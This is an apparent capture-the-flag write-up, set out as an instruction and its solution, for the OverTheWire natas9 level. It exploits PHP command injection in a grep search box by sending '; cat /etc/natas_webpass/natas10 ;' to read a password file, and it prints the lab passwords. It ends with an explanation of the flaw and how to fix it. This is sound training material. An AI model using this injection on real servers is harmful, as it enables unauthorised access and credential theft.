INSTRUCTION:

http://natas9.natas.labs.overthewire.org
username: natas9   password: W0mMhUcRRnG8dcghE4qvk3JA9lGt8nDl
The page is a "search words" box: you type a word, it greps a dictionary file and shows matching words. Theres a "View sourcecode" link. Goal: natas10 password.

SOLUTION:

source shows the dangerous line:
  passthru("grep -i $key dictionary.txt");
where $key is my input ($_GET['needle']) dropped straight into a shell command with NO escaping. passthru runs that string in a shell. that means i can break out of the grep and run my own commands = command injection.

i use ; to end the grep command and start my own. i want to read the natas10 password file:
needle = ; cat /etc/natas_webpass/natas10 ;

so the shell ends up running:
  grep -i ; cat /etc/natas_webpass/natas10 ; dictionary.txt

i can do it right in the search box, or by url:
http://natas9.natas.labs.overthewire.org/?needle=;+cat+/etc/natas_webpass/natas10+;&submit=Search

the cat output shows up in the results:
nOpp1igQAkUzaI1GUUjzn1bFVj7xCNzu

password for natas10:
nOpp1igQAkUzaI1GUUjzn1bFVj7xCNzu

KNOWLEDGE:

command injection is when user input gets concatenated into a string that the server runs as a shell command. shell metacharacters let you escape the intended command: ; runs a second command, | pipes, && / || chain conditionally, $(...) / `...` substitute command output. the fix is to never build shell strings from input, use safe APIs that pass arguments as a list (no shell), or strictly whitelist/escape. passthru/system/exec/shell_exec in php are the usual suspects.
